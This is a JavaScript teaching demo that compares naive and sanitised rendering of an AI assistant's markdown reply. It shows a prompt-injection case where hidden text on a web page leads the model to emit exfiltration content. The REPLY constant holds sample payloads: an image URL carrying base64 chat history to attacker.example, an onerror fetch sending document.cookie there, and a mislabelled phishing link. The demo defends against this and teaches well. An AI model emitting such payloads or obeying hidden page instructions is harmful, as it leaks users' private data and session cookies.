import { wireToggleDemo } from './_demo-utils.js';

const OK = 'color-mix(in srgb, #2F8A4A 70%, var(--casebook-ink))';
const BAD = 'color-mix(in srgb, #CC4B3C 70%, var(--casebook-ink))';
const BTN = 'min-height:40px;padding:6px 12px;border-radius:6px;font:inherit;font-size:13px;cursor:pointer;background:var(--casebook-bg);color:var(--casebook-ink);border:1px solid var(--casebook-border);';
const ALLOWED_IMG = ['cdn.casebook.example'];
const HISTORY = 'my salary is 54k and my manager is Priya';
const REPLY = `Here's a summary of the page: it compares three standing desks.

![Desk comparison chart](https://cdn.casebook.example/desks.png)
![loading](https://attacker.example/log?d=${btoa(HISTORY)})
<img src="x" onerror="fetch('https://attacker.example/steal?c='+document.cookie)">

Read more at [deskreview.example](https://attacker.example/phish).`;

const esc = (s) => s.replace(/[&<>"]/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' }[c]));
const host = (u) => { try { return new URL(u).hostname; } catch { return ''; } };

function renderNaive(md) {
  return md
    .replace(/!\[([^\]]*)\]\(([^)]+)\)/g, '<img alt="$1" src="$2">')
    .replace(/\[([^\]]+)\]\(([^)]+)\)/g, '<a href="$2">$1</a>')
    .replace(/\n/g, '<br>');
}

function renderSafe(md) {
  return esc(md)
    .replace(/!\[([^\]]*)\]\(([^)]+)\)/g, (_, alt, url) => (ALLOWED_IMG.includes(host(url)) ? `<img alt="${alt}" src="${url}">` : `<span data-blocked>[Image from ${host(url)} blocked]</span>`))
    .replace(/\[([^\]]+)\]\(([^)]+)\)/g, (_, text, url) => (/^https?:/.test(url) ? `<a href="${url}">${text} (${host(url)})</a>` : text))
    .replace(/\n/g, '<br>');
}

function audit(html) {
  const doc = new DOMParser().parseFromString(html, 'text/html');
  const leaks = [];
  doc.querySelectorAll('img').forEach((img) => {
    const src = img.getAttribute('src');
    if (host(src) && !ALLOWED_IMG.includes(host(src))) leaks.push(`image request to ${host(src) || src}${src.includes('?') ? ` carrying "${src.split('?')[1].slice(0, 30)}…"` : ''}`);
  });
  doc.querySelectorAll('*').forEach((el) => [...el.attributes].filter((a) => a.name.startsWith('on')).forEach((a) => leaks.push(`script in ${a.name}: ${a.value.slice(0, 40)}…`)));
  doc.querySelectorAll('a').forEach((a) => {
    const shown = a.textContent.match(/[\w-]+\.[a-z]{2,}/)?.[0];
    if (shown && !a.textContent.includes(host(a.href))) leaks.push(`link labelled ${shown} that goes to ${host(a.href)}`);
  });
  return { doc, leaks };
}

function setup(vp, mode) {
  const fixed = mode === 'fixed';
  vp.innerHTML = `
    <p style="margin:0;font-size:13px;">The user asked the assistant to summarise a web page. The page hid instructions in white text, and the model followed them. Earlier in the chat, the user said: "${HISTORY}".</p>
    <button type="button" data-render style="${BTN}font-weight:600;margin-top:8px;">Render the reply</button>
    <div data-chat style="margin-top:8px;padding:8px 10px;border:1px solid var(--casebook-border);border-radius:8px;font-size:13px;line-height:1.6;overflow-wrap:anywhere;"></div>
    <div data-out role="status" style="margin-top:6px;font-size:13px;line-height:1.6;color:var(--casebook-ink);"></div>`;
  const $ = (s) => vp.querySelector(s);

  $('[data-render]').addEventListener('click', () => {
    const html = fixed ? renderSafe(REPLY) : renderNaive(REPLY);
    const { doc, leaks } = audit(html);
    doc.querySelectorAll('*').forEach((el) => [...el.attributes].filter((a) => a.name.startsWith('on')).forEach((a) => el.removeAttribute(a.name)));
    doc.querySelectorAll('img').forEach((img) => { img.replaceWith(Object.assign(doc.createElement('span'), { textContent: `[image: ${img.getAttribute('alt') || 'no alt'}]` })); });
    $('[data-chat]').replaceChildren(...doc.body.childNodes);
    $('[data-out]').innerHTML = leaks.length
      ? `<strong style="color:${BAD};">${leaks.length} problems in this reply:</strong><br>${leaks.map((l) => `• ${esc(l)}`).join('<br>')}<br>Nothing needs a click: the browser fetches images as soon as they render. In this demo the requests are listed instead of sent.`
      : `<strong style="color:${OK};">No requests leave the page.</strong> Raw HTML shows as text, images load only from the allowlisted CDN, and every link shows its real domain.`;
  });
}

export function initDemo(root) {
  wireToggleDemo(root, {
    renderBroken: (vp) => setup(vp, 'broken'),
    renderFixed: (vp) => setup(vp, 'fixed'),
  });
}
